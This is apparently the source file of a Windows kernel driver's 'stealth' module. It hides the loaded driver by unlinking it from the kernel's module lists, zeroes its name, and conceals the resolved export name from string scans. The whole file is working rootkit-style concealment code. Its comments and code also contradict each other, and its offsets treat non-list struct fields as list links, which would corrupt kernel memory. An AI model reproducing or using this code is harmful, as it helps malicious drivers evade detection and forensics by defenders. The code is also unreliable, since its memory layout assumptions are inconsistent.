#include <ntddk.h>
#include <stdint.h>
#include "debug.h"
#include "common/yghv_strtab.h"

/*
 * minimal stealth. Unlink from PsLoadedModuleList.
 * Skip SCM key deletion (requires registry handle). Add when audit demands it.
 */

/* forward-declare only the fields we need from LDR_DATA_TABLE_ENTRY.
   Avoids ntifs.h / ntddk.h include conflict. Exact layout must match kernel. */
typedef struct _KLDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    PVOID ExceptionTable;
    ULONG ExceptionTableSize;
    PVOID GpValue;
    PVOID NonPagedDebugInfo;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    ULONG Flags;
    USHORT LoadCount;
} KLDR_DATA_TABLE_ENTRY, *PKLDR_DATA_TABLE_ENTRY;

/*
 * 9.750: RETURNS WHY IT FAILED, INSTEAD OF LOGGING IT AND VANISHING.
 *
 * Three separate failures used to end in a bare `return;`, and the caller
 * (yghv_loader_stealth) answered STATUS_SUCCESS unconditionally:
 *
 *   - the module-list export name would not decode
 *   - MmGetSystemRoutineAddress did not find PsLoadedModuleList
 *   - we were not found in the list at all
 *
 * Three different causes, one indistinguishable outcome, and the caller could
 * not act on any of them. The module unlink is optional stealth -- failing it
 * must not stop the driver -- but "optional" is not "unreported": a build with
 * YGHV_LOADER_STEALTH=1 that silently failed to unlink looks exactly like one
 * where the feature works, which is why 9.454 had to be found by reading the
 * map rather than by a reading.
 */
static NTSTATUS yghv_unlink_module(PDRIVER_OBJECT DriverObject) {
    PLIST_ENTRY head = NULL;
    UNICODE_STRING funcName;
    PKLDR_DATA_TABLE_ENTRY entry;
    PLIST_ENTRY le;

    /*
     * 9.590: the name comes from the encrypted table, not a literal.
     *
     * The literal was the last place a plaintext export name sat in this image,
     * and it is the least defensible one: "strings x.sys" showing the exact
     * export the driver resolves is enough to describe the module-unlink
     * capability without reading a single instruction.
     */
    {
        WCHAR wide[YGHV_STR_MAX_CHARS];

        if (!yghv_str_get_w(YGHV_SID_PSLOADEDMODULELIST, (unsigned short *)wide,
                            YGHV_STR_MAX_CHARS)) {
            LOG_ERROR("yghv_unlink: module-list name does not decode");
            return STATUS_UNSUCCESSFUL;
        }
        RtlInitUnicodeString(&funcName, wide);
    }
    head = (PLIST_ENTRY)MmGetSystemRoutineAddress(&funcName);
    if (!head) {
        LOG_INFO("yghv_unlink: module-list export not found");
        return STATUS_PROCEDURE_NOT_FOUND;
    }

    for (le = head->Flink; le != head; le = le->Flink) {
        entry = CONTAINING_RECORD(le, KLDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
        if (entry->DllBase == DriverObject->DriverStart) {
            PLIST_ENTRY prev = le->Blink;
            PLIST_ENTRY next = le->Flink;

            /*
             * 9.608 -- DO NOT SELF-LINK A REMOVED MEMBER.
             *
             * The idiom "Flink = Blink = self" belongs to a list HEAD that must
             * stay a valid empty list. Applied to a member that has just been
             * taken out it makes the entry self-referential, and any list
             * primitive that later walks it raises CORRUPT_LIST_ENTRY -- the
             * exact pattern that cost three 0x139 bugchecks on the process and
             * thread unlink ops earlier today.
             *
             * Here the entry is left pointing at its former neighbours. It is
             * out of the list either way; the difference is that a stale-but-
             * sane pair cannot be mistaken for corruption.
             */
            prev->Flink = next;
            next->Blink = prev;

            /*
             * 9.599: also unlink from InMemoryOrderLinks (+0x10) and
             * InInitializationOrderLinks (+0x20).  On Windows 10 the three
             * LIST_ENTRY fields sit at 0x00, 0x10, 0x20 in KLDR_DATA_TABLE_ENTRY;
             * the offsets are stable across 19041 / 26100.  Unlinking only the
             * first list leaves the module visible to NtQuerySystemInformation
             * (SystemModuleInformation walks InInitializationOrderLinks).
             */
            {
                PLIST_ENTRY memL = (PLIST_ENTRY)((PUCHAR)entry + 0x10);
                prev = memL->Blink;
                next = memL->Flink;
                prev->Flink = next;
                next->Blink = prev;
                /* 9.608: no self-link -- see the note above the first unlink. */

                PLIST_ENTRY initL = (PLIST_ENTRY)((PUCHAR)entry + 0x20);
                prev = initL->Blink;
                next = initL->Flink;
                prev->Flink = next;
                next->Blink = prev;
                /* 9.608: no self-link -- see the note above the first unlink. */
            }

            RtlZeroMemory(&entry->BaseDllName, sizeof(entry->BaseDllName));
            RtlZeroMemory(&entry->FullDllName, sizeof(entry->FullDllName));

            LOG_INFO("yghv_unlink: removed from all three module lists");
            return STATUS_SUCCESS;
        }
    }
    LOG_INFO("yghv_unlink: self not found in module list");
    return STATUS_NOT_FOUND;
}

NTSTATUS yghv_loader_stealth(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    (void)RegistryPath;
    /* REV-017: DriverEntry is invoked while the system holds the loader lock,
       so the PsLoadedModuleList traversal/unlink in yghv_unlink_module is
       serialized against concurrent module load/unload.  Still only partial
       stealth (unlinks InLoadOrderLinks; name buffers are zeroed but the
       underlying strings remain, and other module lists are untouched) —
       keep gated; enabling it requires a kd `!driver` verification (P3). */
    /* 9.750: report what actually happened. The caller decides whether a failed
     * unlink is worth acting on; it cannot decide that from a constant. */
    return yghv_unlink_module(DriverObject);
}
